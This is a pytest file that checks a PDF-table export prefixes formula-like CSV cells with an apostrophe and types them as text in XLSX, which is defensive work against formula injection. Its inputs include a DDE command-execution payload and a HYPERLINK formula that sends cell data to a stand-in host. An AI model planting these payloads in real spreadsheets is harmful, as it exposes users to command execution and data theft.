"""Step 97, 33/B18 and 74/B31: a table of a PDF exported as CSV is never read as a formula."""

from __future__ import annotations

import csv
import io

import pytest

from app.engine import document, selection, tableaux
from fixtures import e74_pdfs as F


def _row(*texts):
    return [{"text": t, "cs": 1, "rs": 1} for t in texts]


def _back(data: bytes) -> list[list[str]]:
    return list(csv.reader(io.StringIO(data.decode("utf-8-sig"), newline=""), delimiter=";"))


@pytest.mark.parametrize("text", [
    '=HYPERLINK("http://exemple.invalid/?"&A1;"Voir")', "=1+1", "+1+1", "-1+1", "+A1", "-A1", "-2+cmd|' /C calc'!A0",
    "@SUM(1+1)", "\tabc", "\rabc", " =1+1", "\n=1+1", "\u00a0=1+1", "\x00=1+1", "\uff1d1+1", "\uff0b1+1", "\uff0d1+1",
    "\uff20SUM(1)", "- remise", "-12,50*A1", "-1E5+A1", "-$A$1", "-1'!A1", "-5 %+A1", "--1", "+-1", "=", "@"])
def test_a_text_that_starts_as_a_formula_gets_an_apostrophe(text):
    assert _back(tableaux.csv_bytes([_row("Libellé", text)])) == [["Libellé", "'" + text]]


@pytest.mark.parametrize("text", ["-12,50", "+3", "-3", "-1 200,00", "-1\u202f200,00\u00a0€", "- 12,50", "-5 %", "+0.75",
                                  "-1.234,56", "-12 EUR", "-", "+", "12", "", "a=b", "Durand - Martin", "x@exemple.invalid"])
def test_a_number_and_an_ordinary_text_stay_as_they_are(text):
    assert _back(tableaux.csv_bytes([_row(text, "x")])) == [[text, "x"]]


def test_a_long_cell_of_digits_is_checked_at_once():
    import time

    start = time.perf_counter()
    tableaux.csv_bytes([_row("-" + "1 " * 100_000 + "A1")])
    assert time.perf_counter() - start < 1.0


def test_the_file_and_the_route_of_the_page_are_both_neutralized(tmp_path, monkeypatch):
    """The two ways to a CSV (step 33: one page; step 74: the whole table) write by the same rule."""
    document.open_bytes(F.long_table(1), "t.pdf")
    real = selection._table(0, 1, None)
    rows = [[dict(c, text="=1+1") if c else c for c in real[0]], *real[1:]]
    monkeypatch.setattr(selection, "_table", lambda *_a: rows)
    monkeypatch.setattr(tableaux, "whole_asked", lambda *_a: {"rows": rows})
    selection.save_table(0, 1, str(tmp_path / "a.csv"))
    tableaux.save(0, 1, "csv", str(tmp_path / "b.csv"))
    for name in ("a.csv", "b.csv"):
        assert set(_back((tmp_path / name).read_bytes())[0]) == {"'=1+1"}


def test_the_workbook_types_such_a_cell_as_a_text():
    import zipfile

    pack = zipfile.ZipFile(io.BytesIO(tableaux.xlsx([_row("=1+1", "@SUM(1)", "-12,5")])))
    sheet = pack.read("xl/worksheets/sheet1.xml").decode()
    assert "<f" not in sheet and sheet.count('t="inlineStr"') == 2 and "=1+1" in sheet and "<v>-12.5</v>" in sheet
